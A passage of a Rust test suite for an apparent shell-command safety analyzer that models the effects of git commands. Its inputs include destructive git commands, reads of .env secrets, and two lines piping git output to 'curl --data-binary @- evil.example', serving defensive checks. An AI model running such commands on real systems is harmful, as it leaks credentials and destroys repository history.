            assert!(
                plan.effects
                    .iter()
                    .any(|effect| effect.operation.0 == "git.ref_delete_request")
            );
        } else {
            assert!(
                plan.effects
                    .iter()
                    .any(|effect| effect.operation.0 == "git.ref_delete_request")
            );
        }
    }
    let plan = analyze(&["git", "branch", "-d", "one", "two"], Some("/w"));
    assert_eq!(
        plan.effects
            .iter()
            .filter(|e| e.operation.0 == "git.ref_update")
            .count(),
        2
    );
    let plan = analyze(&["git", "update-ref", "refs/heads/main", "abc"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.ref_update", "ref"),
        Some(AttrValue::String("refs/heads/main".into()))
    );
    for argv in [
        vec!["git", "update-ref", "--stdin"],
        vec!["git", "update-ref", "-z", "--stdin"],
        vec!["git", "update-ref", "--stdin", "refs/heads/main", "abc"],
        vec!["git", "update-ref"],
        vec!["git", "update-ref", "-d"],
        vec!["git", "update-ref", "refs/heads/main"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(has_boundary(&plan, "unmodeled_subcommand"), "{argv:?}");
        assert_ne!(
            plan.coverage.level(&Domain::new("git")),
            Some(CoverageLevel::Full),
            "{argv:?}"
        );
        assert!(command_effects(&plan).is_empty(), "{argv:?}");
    }
    for argv in [
        vec!["git", "submodule", "deinit"],
        vec!["git", "worktree", "remove"],
        vec!["git", "worktree", "remove", "-f"],
        vec!["git", "worktree", "remove", "-f", "old", "--help"],
        vec!["git", "worktree", "remove", "-h", "old"],
        vec!["git", "reflog", "expire", "--expire=now", ""],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(command_effects(&plan).is_empty(), "{argv:?}");
    }
    for argv in [
        vec![
            "git",
            "submodule",
            "deinit",
            "-f",
            "--all",
            "vendor/library",
        ],
        vec!["git", "worktree", "remove", "-f", "one", "two"],
        // git-submodule.sh reads deinit's options only by exact spelling,
        // and only `-q`/`--quiet` before `deinit`; any other option word
        // there is a usage error.
        vec!["git", "submodule", "deinit", "-qf", "vendor/library"],
        vec!["git", "submodule", "deinit", "-f", "--no-force", "lib"],
        vec!["git", "submodule", "deinit", "--forc", "vendor/library"],
        vec!["git", "submodule", "--cached", "deinit", "-f", "lib"],
        vec!["git", "submodule", "-f", "deinit", "vendor/library"],
        // Empty expiries and repository selectors still name a command.
        vec!["git", "gc", "--prune="],
        vec![
            "git",
            "reflog",
            "expire",
            "--expire=",
            "--expire=now",
            "--all",
        ],
        vec!["git", "prune", "--expire", ""],
        vec!["git", "reflog", "expire", "--expire-unreachable=", "--all"],
        vec!["git", "--git-dir", "", "gc", "--prune=now"],
        vec!["git", "--work-tree=", "stash", "clear"],
        vec!["git", "--work-tree=", "push", "--force", "origin", "main"],
        vec!["git", "--git-dir=", "reset", "--hard"],
        vec!["git", "--work-tree", "", "clean", "-fdx"],
        vec!["git", "stash", "drop", ""],
        // gc reads the last `gc.pruneExpire` before its options and refuses
        // an empty one; section and variable names ignore case.
        vec!["git", "-c", "gc.pruneExpire=", "gc", "--prune=now"],
        vec![
            "git",
            "-c",
            "gc.pruneExpire=",
            "maintenance",
            "run",
            "--task",
            "gc",
        ],
        vec![
            "git",
            "-c",
            "GC.pruneexpire=now",
            "-c",
            "gc.PRUNEEXPIRE=",
            "gc",
        ],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0.ends_with("_request")),
            "{argv:?}"
        );
        assert!(
            plan.effects.iter().any(|effect| {
                effect.operation.0 == "process.exec"
                    && effect.attributes.contains_key("argument_rejection")
            }),
            "{argv:?}"
        );
    }
    // Every word after the first path is a pathspec, which a submodule
    // registered at `--force` matches: the force is the one before the path.
    for (argv, force) in [
        (
            vec!["git", "submodule", "deinit", "-f", "lib", "--force"],
            true,
        ),
        (vec!["git", "submodule", "deinit", "lib", "-f"], false),
        (
            vec!["git", "submodule", "-qf", "deinit", "lib", "other"],
            true,
        ),
    ] {
        let plan = analyze(&argv, Some("/w"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.worktree_discard_request")
            .expect("deinit request");
        assert_eq!(
            request.attributes.get("force"),
            Some(&AttrValue::Bool(force)),
            "{argv:?}"
        );
        assert!(
            matches!(
                request.attributes.get("selections"),
                Some(AttrValue::List(selections)) if selections.len() == 2
            ),
            "{argv:?}"
        );
    }
    let plan = analyze(&["git", "worktree", "remove", "--", "--help"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    let plan = analyze(
        &["git", "worktree", "remove", "--unknown", "old"],
        Some("/w"),
    );
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    for (argv, key, path) in [
        (
            vec!["git", "worktree", "remove", "-f", "../old"],
            "worktree_remove",
            Some("fs:/old"),
        ),
        (vec!["git", "worktree", "prune"], "worktree_prune", None),
        (
            vec!["git", "submodule", "deinit", "vendor/library"],
            "submodule",
            Some("fs:vendor/library"),
        ),
        (
            vec!["git", "submodule", "deinit", "--all"],
            "submodule",
            None,
        ),
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard", key),
            Some(AttrValue::Bool(true))
        );
        if key != "worktree_prune" {
            assert_eq!(
                attr(&plan, "git.worktree_discard", "discard_mode"),
                Some(AttrValue::String(
                    if key == "submodule" {
                        "submodule_deinit"
                    } else {
                        key
                    }
                    .into()
                ))
            );
        }
        let effect = plan
            .effects
            .iter()
            .find(|e| e.operation.0 == "git.worktree_discard")
            .unwrap();
        let ResourceExpr::Concrete {
            identity: ResourceIdentity::GitRepository { pathspec, .. },
        } = &effect.resource
        else {
            panic!()
        };
        assert_eq!(
            pathspec
                .as_deref()
                .map(effinterp_proto::display_resource)
                .as_deref(),
            path
        );
    }
    for (argv, op) in [
        (vec!["git", "commit", "-n"], "git.ref_update"),
        (vec!["git", "rebase", "--no-verify"], "git.history_rewrite"),
    ] {
        assert_eq!(
            attr(&analyze(&argv, Some("/w")), op, "no_verify"),
            Some(AttrValue::Bool(true))
        );
    }
    assert!(has_effect(
        &analyze(&["git", "stash", "drop"], Some("/w")),
        "git.recovery_destroy",
        "/w"
    ));
    for (argv, whole, target) in [
        (vec!["git", "stash", "drop"], false, None),
        (
            vec!["git", "stash", "drop", "stash@{2}"],
            false,
            Some("stash@{2}"),
        ),
        (vec!["git", "stash", "clear"], true, None),
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.ref_delete_request", "ref"),
            Some(AttrValue::String("refs/stash".into()))
        );
        assert_eq!(
            attr(&plan, "git.ref_delete_request", "broad"),
            Some(AttrValue::Bool(whole))
        );
        assert_eq!(
            attr(&plan, "git.ref_delete_request", "target"),
            target.map(|s| AttrValue::String(s.into()))
        );
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "git.recovery_destroy_request")
        );
    }
    let symbolic = Engine::new()
        .analyze(&Subject::Shell {
            source: "git stash drop \"$NAME\"".into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    let request = symbolic
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.recovery_destroy_request")
        .expect("stash recovery request");
    assert_eq!(
        request.attributes.get("target_complete"),
        Some(&AttrValue::Bool(false))
    );
    // An entry Nah cannot tell may be any of them: the drop is still
    // requested, with its selection incomplete.
    let deletion = symbolic
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.ref_delete_request")
        .expect("stash ref delete request");
    assert_eq!(
        deletion.attributes.get("selection_complete"),
        Some(&AttrValue::Bool(false))
    );
    assert!(has_boundary(&symbolic, "unrecognized_arguments"));
    // An unmodeled switch keeps the request for the default stash entry.
    let unknown = analyze(&["git", "stash", "drop", "--unknown"], Some("/w"));
    assert!(attr(&unknown, "process.exec", "argument_rejection").is_some());
    for operation in ["git.recovery_destroy_request", "git.ref_delete_request"] {
        let request = unknown
            .effects
            .iter()
            .find(|effect| effect.operation.0 == operation)
            .expect("stash drop request");
        assert_eq!(
            request.attributes.get("target_complete"),
            Some(&AttrValue::Bool(true))
        );
    }
}

#[test]
fn git_read_verbs_and_archive_output_are_modeled() {
    for (argv, operation, key, value) in [
        (
            ["git", "cat-file", "-p", "HEAD:notes.txt", "--future-switch"].as_slice(),
            "git.read",
            "object",
            "HEAD:notes.txt",
        ),
        (
            ["git", "grep", "--no-index", "--future-switch=on", "sample"].as_slice(),
            "git.read",
            "content_selection",
            "directory",
        ),
        (
            ["git", "diff", "-Z", "--", "notes.txt"].as_slice(),
            "git.read",
            "path",
            "notes.txt",
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            plan.effects.iter().any(|effect| {
                effect.operation.0 == operation
                    && effect.attributes.get(key) == Some(&AttrValue::String(value.into()))
            }),
            "{argv:?}: {:?}",
            ops(&plan)
        );
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    for (mode, object) in [
        ("blob", "HEAD:.env"),
        ("-p", "main:config/settings"),
        ("blob", "deadbeef"),
    ] {
        let plan = analyze(
            &["git", "-C", "/repo", "cat-file", mode, object],
            Some("/w"),
        );
        let read = plan
            .effects
            .iter()
            .find(|e| e.operation.0 == "git.read")
            .unwrap();
        assert!(has_effect(&plan, "git.read", "/repo"));
        assert_eq!(
            read.attributes.get("object"),
            Some(&AttrValue::String(object.into()))
        );
        assert_eq!(
            read.attributes.get("mode"),
            Some(&AttrValue::String(mode.into()))
        );
        assert_eq!(
            read.attributes.get("output"),
            Some(&AttrValue::String("stdout".into()))
        );
        assert!(read.provenance.iter().any(|node| matches!(
            plan.provenance[node.0 as usize].kind,
            ProvenanceKind::Argument { index: 5 }
        )));
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "filesystem.read")
        );
        if let Some((revision, path)) = object.split_once(':') {
            for (key, value) in [("revision", revision), ("path", path)] {
                assert_eq!(
                    read.attributes.get(key),
                    Some(&AttrValue::String(value.into()))
                );
            }
            assert_eq!(
                read.attributes.get("historical"),
                Some(&AttrValue::Bool(true))
            );
        }
        assert!(plan.boundaries.is_empty());
    }
    for mode in ["-t", "-s", "-e"] {
        let plan = analyze(&["git", "cat-file", mode, "HEAD:config"], Some("/w"));
        let read = plan
            .effects
            .iter()
            .find(|e| e.operation.0 == "git.read")
            .unwrap();
        assert!(!read.attributes.contains_key("output"));
        assert_eq!(
            read.attributes.get("disclosure"),
            Some(&AttrValue::String("metadata".into()))
        );
    }
    for (verb, mode, object, path, disclosure) in [
        ("cat-file", Some("blob"), "HEAD:.env", ".env", "contents"),
        ("cat-file", Some("-p"), "HEAD:./.env", "./.env", "contents"),
        (
            "cat-file",
            Some("-t"),
            "HEAD:../.env",
            "../.env",
            "metadata",
        ),
        ("cat-file", Some("-s"), "main:.env", ".env", "metadata"),
        ("show", None, "HEAD:.env", ".env", "contents"),
        ("show", None, "HEAD:./.env", "./.env", "contents"),
        (
            "show",
            None,
            "HEAD@{2026-09-20 12:30:00}:.env",
            ".env",
            "contents",
        ),
    ] {
        let mut argv = vec!["git", "--work-tree=/repo", "-C", "/repo/sub", verb];
        argv.extend(mode);
        argv.push(object);
        let plan = analyze(&argv, Some("/elsewhere"));
        let read = plan
            .effects
            .iter()
            .find(|e| e.operation.0 == "git.read")
            .unwrap();
        for (key, value) in [
            ("path", path),
            ("revision", object.rsplit_once(':').unwrap().0),
            ("disclosure", disclosure),
        ] {
            assert_eq!(
                read.attributes.get(key),
                Some(&AttrValue::String(value.into())),
                "{argv:?}: {key}"
            );
        }
        assert_eq!(
            read.attributes.get("historical"),
            Some(&AttrValue::Bool(true))
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "filesystem.read")
        );
    }
    // A pathspec-scoped read prints that path's file content, so the path has
    // to survive on git.read the way an object selector's does. Without it a
    // consumer sees only "this repository was read" and cannot tell which
    // file was printed. Forms that print no file content must not claim one.
    for (argv, path, historical) in [
        (["git", "diff", "--", ".env"].as_slice(), ".env", false),
        (
            ["git", "diff", "HEAD~1", "--", ".env"].as_slice(),
            ".env",
            true,
        ),
        (
            ["git", "diff", "--cached", "--", ".env"].as_slice(),
            ".env",
            true,
        ),
        (["git", "log", "-p", "--", ".env"].as_slice(), ".env", true),
        (["git", "blame", ".env"].as_slice(), ".env", true),
        (
            ["git", "blame", "HEAD", "--", ".env"].as_slice(),
            ".env",
            true,
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.read", "/w"), "{argv:?}");
        for (key, value) in [("path", path), ("disclosure", "contents")] {
            assert_eq!(
                attr(&plan, "git.read", key),
                Some(AttrValue::String(value.into())),
                "{argv:?}: {key}"
            );
        }
        assert_eq!(
            attr(&plan, "git.read", "historical"),
            Some(AttrValue::Bool(historical)),
            "{argv:?}"
        );
    }
    // Nested exclusions used to become named reads because their basename
    // is still a credential filename. Literal mode instead makes the same
    // words filenames, and a positive name beside an exclusion still reads.
    for (source, path) in [
        ("git diff -- ':!config/.env'", None),
        ("git grep TOKEN -- ':^config/.pypirc'", None),
        ("git log -p -- ':(top,exclude)config/.env'", None),
        ("git whatchanged -p -- ':/!config/.env'", None),
        ("git --noglob-pathspecs grep TOKEN -- ':!**/.env'", None),
        ("GIT_LITERAL_PATHSPECS=0 git diff -- ':!config/.env'", None),
        (
            "GIT_LITERAL_PATHSPECS=1 git --no-literal-pathspecs diff -- ':!config/.env'",
            None,
        ),
        (
            "git --literal-pathspecs diff -- ':!config/.env'",
            Some(":!config/.env"),
        ),
        (
            "GIT_LITERAL_PATHSPECS=1 git log -p -- ':!config/.env'",
            Some(":!config/.env"),
        ),
        (
            "GIT_LITERAL_PATHSPECS=$MODE git diff -- ':!config/.env'",
            Some(":!config/.env"),
        ),
        ("git blame ':!config/.env'", Some(":!config/.env")),
        (
            "git diff -- config/.env ':!config/.env'",
            Some("config/.env"),
        ),
        (
            "git grep TOKEN -- config/.env ':(exclude)config/.env'",
            Some("config/.env"),
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env_unset: BTreeSet::from(["GIT_LITERAL_PATHSPECS".into()]),
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        let reads = plan
            .effects
            .iter()
            .filter(|effect| effect.operation.0 == "git.read")
            .filter_map(|effect| effect.attributes.get("path"))
            .cloned()
            .collect::<Vec<_>>();
        assert_eq!(
            reads,
            path.map(|path| AttrValue::String(path.into()))
                .into_iter()
                .collect::<Vec<_>>(),
            "{source}"
        );
    }
    let unknown_mode = analyze(&["git", "grep", "TOKEN", "--", ":!config/.env"], Some("/w"));
    assert_eq!(
        attr(&unknown_mode, "git.read", "path"),
        Some(AttrValue::String(":!config/.env".into()))
    );
    for (source, kind, path, partial) in [
        ("git grep TOKEN ':/'", "tracked", Some(":/"), false),
        ("git grep TOKEN ':!'", "tracked", Some(":!"), false),
        ("git diff ':(top)'", "diff", Some(":(top)"), false),
        ("git diff HEAD ':^'", "head-diff", Some(":^"), false),
        ("git grep TOKEN ':(attr:fixture)'", "tracked", None, true),
        ("git diff ':(attr:fixture)'", "diff", None, true),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env_unset: BTreeSet::from(["GIT_LITERAL_PATHSPECS".into()]),
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        let selection = &plan
            .effects
            .iter()
            .find(|effect| effect.attributes.contains_key("content_selection"))
            .expect(source)
            .attributes;
        assert_eq!(
            selection.get("content_selection"),
            Some(&AttrValue::String(kind.into())),
            "{source}"
        );
        assert_eq!(
            selection.get("content_pathspecs"),
            Some(&strings(&path.into_iter().collect::<Vec<_>>())),
            "{source}"
        );
        assert_eq!(
            plan.coverage.level(&Domain::new("git")),
            Some(if partial {
                CoverageLevel::Partial
            } else {
                CoverageLevel::Full
            }),
            "{source}"
        );
    }
    // Colon revisions must not become empty path selections at full coverage.
    for source in [
        "git grep TOKEN ':/tweak'",
        "git grep TOKEN ':!*.txt'",
        "git grep TOKEN ':/*.env'",
        "git diff ':/initial'",
        "git grep TOKEN ':.env'",
        "git grep TOKEN ':0:.env'",
        "GIT_LITERAL_PATHSPECS=1 git grep TOKEN ':.env'",
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(
            plan.effects.iter().all(|effect| {
                !effect.attributes.contains_key("content_selection")
                    && !effect.attributes.contains_key("path")
            }),
            "{source}"
        );
        assert_eq!(
            plan.coverage.level(&Domain::new("git")),
            Some(CoverageLevel::Partial),
            "{source}"
        );
    }
    // An operand the shell computes may name a working file, and a computed
    // revision may be one commit, which is compared with the working tree.
    // The read is then stated of an unresolved path. Both sides recorded
    // (the index, two commits, a written range) read no working file.
    for (source, working_read) in [
        ("git grep TOKEN -- \"$FILE\" ':!.env'", true),
        ("git grep TOKEN \"$FILE\"", true),
        ("git grep --cached TOKEN -- \"$FILE\"", false),
        ("git grep TOKEN HEAD -- \"$FILE\"", false),
        ("git diff -- \"$FILE\"", true),
        ("git diff HEAD \"$FILE\"", true),
        ("git diff \"$REV\" -- \"$FILE\"", true),
        ("git diff --cached \"$REV\" -- \"$FILE\"", false),
        ("git diff HEAD~1 HEAD -- \"$FILE\"", false),
        ("git diff HEAD~1..HEAD -- \"$FILE\"", false),
        ("git diff \"$REV\"..HEAD -- \"$FILE\"", false),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            plan.effects.iter().any(|effect| {
                effect.operation.0 == "filesystem.read"
                    && !matches!(effect.resource, ResourceExpr::Concrete { .. })
            }),
            working_read,
            "{source}"
        );
    }
    use effinterp_engine::{
        SourceRefusal, SourceRequest, SourceResolver, SourceResponse, UnavailableReason,
    };
    struct UnavailableSources;
    impl SourceResolver for UnavailableSources {
        fn resolve(&self, _: SourceRequest<'_>) -> SourceResponse {
            SourceResponse::Refused(SourceRefusal::Unavailable(UnavailableReason::Missing))
        }
        fn siblings(&self, _: &str) -> Option<Vec<String>> {
            None
        }
    }
    for (command, unknown_reason) in [
        ("git grep TOKEN", "unrecognized_arguments"),
        ("git diff", "dynamic_source"),
        ("git show HEAD", "dynamic_source"),
        ("git log -p", "dynamic_source"),
        ("git stash show -p", "dynamic_source"),
    ] {
        for (prefix, operand, cwds, reason) in [
            (
                "",
                "\"$FILE\"",
                &[None, Some("/w")][..],
                Some(unknown_reason),
            ),
            ("", "\"$(cat x)\"", &[Some("/w")][..], Some(unknown_reason)),
            ("", "\"$HOME/.env\"", &[Some("/w")][..], None),
            // `pwd` prints the cwd, so the operand is the literal `/w/.env`.
            ("", "\"$(pwd)/.env\"", &[Some("/w")][..], None),
            (
                "if [ -n \"$(cat y)\" ]; then FILE=.env; else FILE=README.md; fi; ",
                "\"$FILE\"",
                &[Some("/w")][..],
                (command == "git stash show -p").then_some("unrecognized_arguments"),
            ),
            (
                "FILE=\"$(pwd)/.env\"; ",
                "\"$FILE\"",
                &[Some("/w")][..],
                None,
            ),
        ] {
            for cwd in cwds {
                let source = format!("{prefix}{command} -- {operand}");
                let plan = Engine::new()
                    .with_resolver(Box::new(UnavailableSources))
                    .analyze(&Subject::Shell {
                        source: source.clone(),
                        cwd: cwd.map(str::to_owned),
                        context: HostContext {
                            env: BTreeMap::from([
                                ("ORACLE_CONTEXT".into(), "present".into()),
                                ("HOME".into(), "/w".into()),
                            ]),
                            ..Default::default()
                        },
                    })
                    .unwrap();
                assert_eq!(
                    plan.coverage.level(&Domain::new("git")),
                    Some(if reason.is_some() {
                        CoverageLevel::Partial
                    } else {
                        CoverageLevel::Full
                    }),
                    "{source}: {:?}",
                    plan.boundaries
                );
                let boundaries = plan
                    .boundaries
                    .iter()
                    .filter(|boundary| boundary.domains.contains(&Domain::new("git")))
                    .collect::<Vec<_>>();
                assert_eq!(
                    boundaries.len(),
                    usize::from(reason.is_some()),
                    "{source}: {boundaries:?}"
                );
                let Some(reason) = reason else {
                    assert!(
                        command == "git stash show -p"
                            || plan.effects.iter().any(|effect| {
                                effect.attributes.contains_key("content_selection")
                            }),
                        "{source}"
                    );
                    continue;
                };
                assert_eq!(boundaries[0].reason.as_str(), reason, "{source}");
                assert!(boundaries[0].provenance.iter().any(|reference| {
                    matches!(plan.provenance[reference.0 as usize].kind, ProvenanceKind::Argument { index }
                        if index as usize == command.split_whitespace().count() + 1)
                }), "{source}");
                if prefix.is_empty() {
                    let start = source.rfind(operand).unwrap() as u32;
                    assert!(
                        effinterp_engine::operand::operand_cites(
                            &plan,
                            &boundaries[0].provenance,
                            (start, start + operand.len() as u32),
                        ),
                        "{source}"
                    );
                }
            }
        }
    }
    for source in [
        "git log -- \"$(cat x)\"",
        "git log --stat -- \"$(cat x)\"",
        "git log -p --name-only -- \"$(cat x)\"",
        "git diff --stat -- \"$(cat x)\"",
        "git diff --quiet -- \"$(cat x)\"",
        "git show --stat HEAD -- \"$(cat x)\"",
        "git grep -l TOKEN -- \"$(cat x)\"",
        "git stash show -- \"$(cat x)\"",
        "git stash show -u -- \"$(cat x)\"",
        "git stash show --include-untracked -- \"$(cat x)\"",
        "git stash show --stat -- \"$(cat x)\"",
        "git stash show -p --name-only -- \"$(cat x)\"",
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            plan.coverage.level(&Domain::new("git")),
            Some(CoverageLevel::Full),
            "{source}: {:?}",
            plan.boundaries
        );
    }
    for argv in [
        ["git", "log", "--", ".env"].as_slice(),
        ["git", "diff", "--stat", "--", ".env"].as_slice(),
        ["git", "diff", "-s", "--", ".env"].as_slice(),
        ["git", "log", "-p", "--name-only", "--", ".env"].as_slice(),
        ["git", "diff", "--cached"].as_slice(),
        ["git", "blame", "HEAD", ".env"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.read", "/w"), "{argv:?}");
        assert_eq!(attr(&plan, "git.read", "path"), None, "{argv:?}");
    }

    let chained = analyze(
        &["git", "-C", "/repo", "-C", "sub", "show", "HEAD:./.env"],
        Some("/w"),
    );
    assert_eq!(
        attr(&chained, "git.read", "path"),
        Some(AttrValue::String("./.env".into()))
    );
    assert!(
        !chained
            .effects
            .iter()
            .any(|e| e.operation.0 == "filesystem.read")
    );
    for object in [":.env", ":0:.env", ":/message", "HEAD:", "HEAD:/absolute"] {
        let plan = analyze(&["git", "cat-file", "-p", object], Some("/w"));
        assert_eq!(
            attr(&plan, "git.read", "object"),
            Some(AttrValue::String(object.into()))
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "filesystem.read"),
            "{object}"
        );
    }
    for mode in [
        "--batch",
        "--batch-check",
        "--batch=%(objectname)",
        "--batch-command",
    ] {
        let plan = analyze(&["git", "cat-file", mode], Some("/w"));
        assert_eq!(plan.boundaries.len(), 1);
        assert!(has_boundary(&plan, "input_determined_arguments"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| matches!(e.operation.0.as_str(), "filesystem.read" | "git.read"))
        );
    }
    {
        use effinterp_engine::{
            SourceRefusal, SourceRequest, SourceResolver, SourceResponse, UnavailableReason,
        };
        struct Repository;
        impl SourceResolver for Repository {
            fn resolve(&self, request: SourceRequest<'_>) -> SourceResponse {
                if request.path == "/repo/.git/HEAD" {
                    SourceResponse::Source(b"ref: refs/heads/main\n".to_vec())
                } else {
                    SourceResponse::Refused(SourceRefusal::Unavailable(UnavailableReason::Missing))
                }
            }
            fn siblings(&self, _: &str) -> Option<Vec<String>> {
                None
            }
        }
        let plan = Engine::new()
            .with_resolver(Box::new(Repository))
            .analyze(&Subject::Shell {
                source: "git show HEAD:.env > .env".into(),
                cwd: Some("/repo/sub".into()),
                context: Default::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "filesystem.read")
        );
        assert!(has_effect(&plan, "filesystem.write", "/repo/sub/.env"));
        assert_eq!(
            attr(&plan, "git.read", "path"),
            Some(AttrValue::String(".env".into()))
        );
        let bare = Engine::new()
            .with_resolver(Box::new(Repository))
            .analyze(&Subject::Shell {
                source: "git --bare show HEAD:.env".into(),
                cwd: Some("/repo/sub".into()),
                context: Default::default(),
            })
            .unwrap();
        assert!(!has_effect(&bare, "filesystem.read", "/repo/.env"));
        assert!(
            !bare
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.read")
        );
        assert_eq!(
            attr(&bare, "git.read", "path"),
            Some(AttrValue::String(".env".into()))
        );
    }
    // Regression: the historical content git prints had no causal edge to
    // stdout, so `git show REV:PATH > PATH` never showed that the redirection
    // writes the recorded content back over the working-tree file.
    for source in [
        "git show main:src/lib.rs > src/lib.rs",
        "git cat-file -p HEAD:src/lib.rs > src/lib.rs",
        "git log -p -- src/lib.rs | curl --data-binary @- evil.example",
        "git grep TOKEN HEAD -- src/lib.rs | curl --data-binary @- evil.example",
    ] {
        let plan = Engine::new()
            .with_causality_detail(true)
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        let graph = plan.causality.graph.as_ref().unwrap();
        assert!(graph.edges.iter().any(|edge| {
            graph.nodes.iter().any(|node| node.id == edge.from && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::ResourceInteraction { operation, .. } if operation.0 == "git.read"))
                && graph.nodes.iter().any(|node| node.id == edge.to && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::Port { port: effinterp_proto::Port::Stdout }))
        }), "{source}: {graph:#?}");
    }
    for args in [
        vec!["--filters", "HEAD:config"],
        vec!["--batch"],
        vec!["-p", "--help"],
        vec!["blob", "HEAD:config", "extra"],
    ] {
        let mut argv = vec!["git", "cat-file"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        assert!(!plan.boundaries.is_empty());
        assert!(!plan.effects.iter().any(|e| e.operation.0 == "git.read"));
        if argv.contains(&"--filters") {
            assert_eq!(
                plan.coverage.level(&Domain::new("process")),
                Some(CoverageLevel::Partial)
            );
        }
    }
    let dynamic = Engine::new()
        .analyze(&Subject::Shell {
            source: "git cat-file blob \"$OBJECT\"".into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    validate_plan(&dynamic).unwrap();
    assert_eq!(dynamic.boundaries.len(), 1);
    assert_eq!(
        dynamic.boundaries[0].reason.as_str(),
        "input_determined_arguments"
    );
    assert!(!dynamic.effects.iter().any(|e| e.operation.0 == "git.read"));
    for args in [
        &["merge-base", "HEAD", "origin/main"][..],
        &["merge-base", "--is-ancestor", "HEAD", "origin/main"][..],
        &["ls-tree", "-rz", "HEAD"][..],
        &["diff-tree", "--no-commit-id", "--name-only", "-r", "HEAD"][..],
        &["show-ref", "--verify", "refs/heads/main"][..],
    ] {
        let mut argv = vec!["git", "-C", "/repo"];
        argv.extend_from_slice(args);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.read", "/repo"), "{argv:?}");
        assert!(
            plan.boundaries.is_empty(),
            "{argv:?}: {:?}",
            plan.boundaries
        );
    }
    let plan = analyze(
        &["git", "diff-tree", "--output=changes", "HEAD"],
        Some("/w"),
    );
    assert!(!plan.boundaries.is_empty());
    for output in [
        &["-o", "out.tar"][..],
        &["-oout.tar"][..],
        &["--output=out.tar"][..],
    ] {
        let mut argv = vec!["git", "-C", "/repo", "archive", "HEAD"];
        argv.extend_from_slice(output);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "filesystem.write", "/repo/out.tar"));
        assert!(plan.boundaries.is_empty());
    }
    let plan = analyze(&["git", "archive", "HEAD"], Some("/w"));
    assert!(has_effect(&plan, "git.read", "/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|e| e.operation.0 == "filesystem.write")
    );
    for argv in [
        &["git", "archive", "--output"][..],
        &["git", "archive", "--future", "out.tar", "HEAD"][..],
        &["git", "archive", "--remote=host", "HEAD"][..],
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(!plan.boundaries.is_empty());
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "filesystem.write")
        );
    }
}

/// The same documented filename-selection classes apply to both CLI and
/// environment encodings. An unobserved selection does not erase the
/// operation or any explicitly named file.
#[test]
fn git_content_selection_classifies_supplied_configuration() {
    for (key, value, observed, observed_history) in [
        ("core.quotePath", "false", true, true),
        ("color.ui", "false", true, true),
        ("advice.detachedHead", "false", true, true),
        ("column.ui", "never", true, true),
        ("USER.Name", "Fixture User", true, true),
        ("author.email", "fixture@example.invalid", true, true),
        ("init.defaultBranch", "example", true, true),
        ("status.relativePaths", "false", true, true),
        ("status.showUntrackedFiles", "no", true, true),
        ("core.abbrev", "12", true, true),
        ("diff.context", "4", true, true),
        ("diff.renames", "false", true, false),
        ("grep.patternType", "fixed", true, false),
        ("grep.fullName", "true", true, true),
        ("core.quotePath", "invalid", false, false),
        ("core.worktree", "tree", false, false),
        ("alias.x", "status", false, false),
        ("core.hooksPath", "hooks", false, false),
        ("core.editor", "fixture-editor", false, false),
        ("core.excludesFile", "ignore", false, false),
        ("core.attributesFile", "attributes", false, false),
        ("filter.example.clean", "fixture-filter", false, false),
        ("diff.external", "fixture-diff", false, false),
        ("diff.relative", "true", false, false),
        ("grep.fallbackToNoIndex", "true", false, false),
        ("include.path", "example", false, false),
